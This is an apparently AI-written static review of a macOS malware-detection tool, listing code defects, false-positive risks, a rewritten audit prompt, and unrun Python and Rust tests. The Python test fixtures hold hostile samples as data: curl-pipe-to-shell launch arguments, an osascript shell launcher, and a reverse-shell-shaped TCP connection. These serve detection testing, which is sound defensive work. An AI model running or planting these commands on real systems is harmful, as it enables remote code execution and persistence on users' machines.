## Cycle 3: Fable 5.2 (Dec 24, 2026)

**Static review only.** This session declined `pytest`, `python3 -c`, `cargo` and the shared-memory brief, so nothing was executed and no files were changed. Every RED label below comes from reading the code. Tags: **R** = read at file:line, **M** = macOS behaviour from memory, unconfirmed on a Mac.

### 1. What the prompt is missing

| Missing | Effect seen in the repo |
|---|---|
| Threat model: adversary picks names, bundle IDs, plist contents, `$PATH` | Detection leans on a 5-name denylist and a `com.apple.` prefix, both attacker-chosen |
| Run conditions: macOS versions, user or root, Full Disk Access or not | An unreadable probe returns empty, which reads as clean |
| Ground truth and a false-positive budget | 6 synthetic tests and no real macOS captures; the build host is `x86_64-unknown-linux-gnu` |
| "Read-only" as a testable invariant | Nothing enforces it; tools resolve through `$PATH` |
| What the Rust kernel owns and which property to prove | Python never calls it; `Spec.lean` states `True` |
| A fallback when a tool is blocked | The Anneal block ended the verification track |
| Prior-cycle input and execution rights | `cycle-1-opus.md` is 0 bytes; this cycle cannot run tests |

### 2. Why not built

- **Anneal verification.** The toolchain download fails TLS (UnknownIssuer), so `cargo anneal` never ran. Fixing the certificate would still certify nothing, for three reasons:
  - `Spec.lean:15-16` specifies `True`.
  - `Proof.lean:15-16` is a placeholder hole.
  - No Python code calls the kernel.
- **Login Items.** The README names them, but there is no check.
- **PID verification.** It is a `ps comm` join only (`core.py:44-49`), with no kernel path and no code signature.
- **Cycles 2, 5, 7.** Carbon and Neon need a browser sign-in.
- **Real-Mac validation.** No fixture from a Mac exists, so no false-positive rate can be stated.

### 3. Rewritten prompt

```text
ROLE  macOS detection engineer reviewing mac-watchdog (read-only auditor). Cycle N of 7.
      Append to docs/REPROMPT-CYCLES.md; never rewrite earlier cycles.
READ  src/mac_watchdog/core.py, cli.py, tests/test_core.py, rust/src/lib.rs, rust/proof/*.lean,
      README.md, earlier cycle sections. Cite file:line for every claim.
THREAT MODEL  Commodity RAT, stalkerware or adware on a personal Mac, macOS 13-15. Tool runs as
      the logged-in user, with and without Full Disk Access and sudo. The adversary chooses
      process names, bundle IDs, plist contents and paths, and can edit $PATH and the baseline
      file. Kernel and firmware implants are out of scope.
INVARIANTS (one test each)
  1 Read-only: subprocess argv from an absolute-path allowlist; no writes, no network; SQLite mode=ro.
  2 No false clean: each probe reports ok | unreadable | failed with a reason; a degraded run
    never prints "No findings" and exits 3.
  3 No crash on hostile input: any plist, lsof line, TCC row or baseline yields a finding or a note.
  4 Attacker-chosen strings never lower severity and are escaped before printing.
TASKS, in order
  A Defects in current code, each with a minimal failing test.
  B False negatives: persistence and grants the tool cannot see, ranked by prevalence.
  C False positives: per rule, name the legitimate software that trips it. Budget on a clean
    developer Mac: 0 high, at most 5 medium.
  D Rust kernel: name the Python decision it owns, then wire it or delete it. State bound,
    monotonicity and exact-sum properties; prove finite domains by exhaustive enumeration.
    Anneal is blocked by TLS UnknownIssuer: no TLS bypass, no verification claim.
  E Specify a capture script the user runs on a real Mac (lsof -F, ps, plists, TCC rows, redacted).
EVIDENCE  Tag each claim RUN (command and output), READ (file:line) or RECALLED (needs a Mac).
      If you cannot execute tests, say so in the first line. Blocked is reported as blocked.
OUTPUT  Markdown under "## Cycle N: <model>", at most 120 lines: improvements table
      (priority | file:line | change | test), FP table (rule | who trips it | fix),
      runnable tests, open questions.
```

### 4. Run: concrete improvements

| P | Where | Defect and change | Test |
|---|---|---|---|
| 0 | `core.py:17-21`, `:87` | **R** `run()` returns `""` on any failure and TCC errors are swallowed, so a Mac without Full Disk Access reports zero privacy findings. Add per-probe status, `report["coverage"]`, an INCOMPLETE banner and exit 3. | `test_failed_probes_are_not_clean`, `test_tcc_unreadable_is_surfaced` |
| 0 | `core.py:61-62`, `:71` | **R** One hostile plist kills the audit: a non-dict root raises AttributeError, dict `ProgramArguments` raises KeyError, a non-string arg raises TypeError. Validate types and report malformed as medium. | `test_hostile_plist_never_crashes` |
| 0 | `core.py:68-74` | **R** Only `args[0]` is inspected. `/bin/sh -c "curl … \| sh"` with RunAtLoad gets no finding. Scan all args; flag interpreter plus `-c`, `-e` or a script in a writable path. | `test_interpreter_launchers_flagged` |
| 0 | `core.py:91` | **R** A `com.apple.` client is hidden, yet bundle IDs are self-declared. Read `client_type`, `csreq`, `last_modified`; suppress only when the requirement decodes to `anchor apple` (**M**: `/usr/bin/csreq -r- -t`). | `test_tcc_apple_prefix_is_not_trust` |
| 0 | `core.py:46`, `:94`, `:101` | **R** `ps`, `lsof`, `crontab` resolve through `$PATH`. Use `/bin/ps`, `/usr/sbin/lsof`, `/usr/bin/crontab` and a fixed env. | `test_read_only_absolute_allowlist` |
| 1 | `core.py:108-111`, `:113-117` | **R** The diff keys on (label, program), so a changed payload in args is invisible and cron is not diffed. `markdown()` never prints the diff, so `--baseline` without `--json` shows nothing. | `test_diff_sees_arg_and_cron_changes`, `test_markdown_shows_diff` |
| 1 | `core.py:40`, `:71` | **R** Path rules are substring matches. Anchor them and add `/private/var/folders/` (**M**: the real `$TMPDIR`). | `test_path_rules_are_anchored` |
| 1 | `core.py:54` | **R** `home=` maps both LaunchAgents dirs to one folder, so every item is returned twice. | `test_no_duplicate_items` |
| 1 | `core.py:113-117` | **R** Labels and paths print raw. Escape sequences from a binary plist can erase a finding on screen. Escape control characters and backticks. | `test_report_strips_terminal_escapes` |
| 1 | `core.py:31-42` | **R** A shell holding an established TCP socket (reverse-shell shape) is not flagged. | `test_shell_holding_tcp_socket_flagged` |
| 1 | `core.py:10` | **M** Input Monitoring (`kTCCServiceListenEvent`, the keylogging grant) is absent. Add it with `kTCCServicePostEvent` and `kTCCServiceAppleEvents`. | fixture row |
| 2 | `core.py:44-49`, `:101` | **M** `ps comm` can be a relative path, and non-root `lsof` sees only the user's own processes. Use `proc_pidpath`, `lsof -F`, add `-sTCP:LISTEN`, record euid in coverage. | needs Mac fixture |
| 2 | new | **M** Unseen persistence: Login Items (`sfltool dumpbtm`), in-bundle `Contents/Library/LaunchAgents`, `~/.ssh/authorized_keys`, shell rc files, configuration profiles. | needs Mac fixture |
| 2 | `lib.rs:8`, `Spec.lean:15-16` | **R** The clamp is unreachable (maximum sum is 100) and the kernel is unused. Mirror `risk_score` in Python against one shared 16-row table, or delete the crate. Replace `True` before any Anneal claim. | Rust tests below |
| 2 | `cli.py:6-8` | **R** No `darwin` guard, a missing baseline file gives a traceback, and the stored `baseline_id` is never rechecked. | n/a |

### 5. False positive risks

| Rule | Who trips it | Fix |
|---|---|---|
| Every non-Apple TCC grant is medium (`core.py:91`) | Zoom, Chrome, Teams, terminals, backup tools: likely dozens of mediums on a normal Mac | Tier by service (Mic and Camera low); alert on baseline diff and recent `last_modified` |
| KeepAlive is low (`:73`); `/bin/` and `/usr/bin/` are not in `APPLE_PREFIXES` (`:7`) | Docker, Tailscale, vendor updaters, any job launched through `/bin/sh` | Collapse to one info line with Team ID |
| `/tmp/` substring is high (`:40`, `:71`) | Any `…/tmp/…` project dir; Bazel output under `/private/var/tmp/_bazel_*` (**M**) | Anchored prefixes; medium unless also persistent |
| `/.cache/` and `/Users/Shared/` are high (`:40`) | Puppeteer's Chrome in `~/.cache/puppeteer`; Epic Games in `/Users/Shared` (**M**) | Medium, then check signature |
| Name denylist with unknown path is high (`:38`) | A process that starts after `ps` but before `lsof` has no path (`:101` runs `ps` first) | Resolve the path per PID after lsof; unknown path is a coverage note |
| "Unreadable launch plist" (`:70`) | Root-only plists read as a normal user are reported as malformed | Separate permission-denied from parse error |
| Cron count (`:94`) | `PATH=` and `MAILTO=` lines and indented comments count as entries | Parse schedule lines only |
| Baseline diff | TCC unreadable at baseline and readable now makes every grant "new" | Compare only probes that were ok in both runs |

The fixes add their own risks: a temp-dir rule will catch app-translocated apps and updaters, and unverified `com.apple.*` clients will show until `csreq` decoding works.

### 6. Tests (unrun)

`tests/test_cycle3.py`: 12 functions, 16 cases, all RED against current code by reading. Fix 4 replaces the second assert of the existing `test_tcc`. `core.audit()` reads the real launch directories when run on a Mac.

```python
import plistlib, sys, pytest
sys.path.insert(0, "src")
from mac_watchdog import core
from mac_watchdog.core import *

def _home(tmp_path, obj):
    d = tmp_path / "LaunchAgents"; d.mkdir(); (d / "x.plist").write_bytes(plistlib.dumps(obj)); return tmp_path

def test_no_duplicate_items(tmp_path):
    assert len(launch_items(home=_home(tmp_path, {"Label": "x", "ProgramArguments": ["/usr/bin/true"]}))) == 1

@pytest.mark.parametrize("obj", [["not", "a", "dict"], {"ProgramArguments": {"a": 1}}, {"ProgramArguments": [123]}])
def test_hostile_plist_never_crashes(tmp_path, obj):
    persistence_findings(launch_items(home=_home(tmp_path, obj)))

@pytest.mark.parametrize("args", [["/bin/sh", "-c", "curl -s http://x/p | sh"],
    ["/usr/bin/python3", "/tmp/.x.py"], ["/usr/bin/osascript", "-e", 'do shell script "x"']])
def test_interpreter_launchers_flagged(args):
    f = persistence_findings([{"path": "p", "label": "l", "program": args[0], "args": args, "run_at_load": True, "keep_alive": False}])
    assert f and f[0].severity in ("medium", "high")

def test_path_rules_are_anchored():
    row = lambda pid: [{"command": "node", "pid": pid, "user": "u", "name": "x"}]
    assert not network_findings(row(1), {1: "/Users/u/code/tmp/server"})
    assert network_findings(row(2), {2: "/private/var/folders/ab/cd/T/x"})

def test_shell_holding_tcp_socket_flagged():
    assert network_findings([{"command": "bash", "pid": 9, "user": "u", "name": "10.0.0.5:50000->203.0.113.7:4444 (ESTABLISHED)"}], {9: "/bin/bash"})

def test_tcc_apple_prefix_is_not_trust():
    assert tcc_findings([{"service": "Full Disk Access", "client": "com.apple.updater.helper", "db": "x"}])

def test_tcc_unreadable_is_surfaced(tmp_path):
    bad = tmp_path / "TCC.db"; bad.write_bytes(b"junk")
    grants, status = tcc_grants([str(bad)])
    assert grants == [] and status[str(bad)] != "ok"

def test_failed_probes_are_not_clean(monkeypatch):
    def boom(cmd, **k): raise FileNotFoundError(cmd[0])
    monkeypatch.setattr(core.subprocess, "run", boom); r = core.audit()
    assert r["coverage"]["lsof"] != "ok" and "INCOMPLETE" in core.markdown(r)

def test_read_only_absolute_allowlist(monkeypatch):
    seen = []
    def rec(cmd, **k): seen.append(list(cmd)); return type("P", (), {"stdout": "", "stderr": "", "returncode": 0})()
    monkeypatch.setattr(core.subprocess, "run", rec); core.audit()
    assert seen and {c[0] for c in seen} <= {"/bin/ps", "/usr/sbin/lsof", "/usr/bin/crontab"}
    assert all(c[1:] == ["-l"] for c in seen if c[0] == "/usr/bin/crontab")

def test_diff_sees_arg_and_cron_changes():
    a = {"label": "x", "program": "/bin/sh", "args": ["/bin/sh", "-c", "true"]}; b = dict(a, args=["/bin/sh", "-c", "curl x | sh"])
    d = diff_baseline({"launch_items": [a], "tcc_grants": [], "cron": []},
                      {"launch_items": [b], "tcc_grants": [], "cron": ["* * * * * /tmp/x"]})
    assert d["new_launch_items"] and d["new_cron"]

def test_markdown_shows_diff():
    r = {"baseline_id": "b", "findings": [], "coverage": {}, "diff": {"new_launch_items": [("evil", "/tmp/x")], "new_tcc_grants": []}}
    assert "evil" in markdown(r)

def test_report_strips_terminal_escapes():
    f = persistence_findings([{"path": "p", "label": "x\x1b[2K\x1b[1A", "program": "/tmp/x", "args": ["/tmp/x"]}])
    assert f and "\x1b" not in markdown({"baseline_id": "b", "coverage": {}, "findings": [x.dict() for x in f]})
```

Rust, inside `mod tests` in `rust/src/lib.rs`. These should pass on the current kernel. The first is a proof by enumeration of the 16-input domain and needs no Anneal.

```rust
#[test] fn risk_score_exhaustive() {
    let f = |m: u32| risk_score(m & 1 != 0, m & 2 != 0, m & 4 != 0, m & 8 != 0);
    for m in 0..16u32 {
        let s = f(m);
        assert_eq!(s, 50 * (m & 1) + 10 * ((m >> 1) & 1) + 25 * ((m >> 2) & 1) + 15 * ((m >> 3) & 1));
        assert!(s <= 100);                                    // the clamp at lib.rs:8 is dead code
        for bit in 0..4 { assert!(f(m | (1 << bit)) >= s); }  // monotone in every flag
        if m & 1 != 0 { assert_eq!(severity(s), 2); }         // unusual path alone is high
    }
}
#[test] fn severity_boundaries() {
    for (s, want) in [(0u32, 0u32), (24, 0), (25, 1), (49, 1), (50, 2), (100, 2), (u32::MAX, 2)] { assert_eq!(severity(s), want); }
}
#[test] fn cap_is_min_of_sum_and_cap() {
    for (a, b, c) in [(0u32, 0u32, 0u32), (90, 90, 100), (1, 2, 100), (5, 6, 0), (u32::MAX, 1, 100), (u32::MAX, u32::MAX, u32::MAX)] {
        let r = saturating_add_cap(a, b, c);
        assert_eq!(r as u64, (a as u64 + b as u64).min(c as u64));
        assert_eq!(r, saturating_add_cap(b, a, c));
    }
}
```

### 7. Open questions

1. Should the tool expect sudo and Full Disk Access, or run degraded and say so? Granting Full Disk Access to a terminal extends it to everything launched from that terminal.
2. Wire the Rust kernel into Python severity, or delete it? I would wire it, because monotone severity is the one property an Anneal proof could mean something for.
3. Can you run a capture script on a real Mac? Every **M** row and the false-positive budget stay unconfirmed until then.

Not done this cycle: the shared-memory brief and summary entry (declined), the skill-finder search (not attempted), and any test execution.
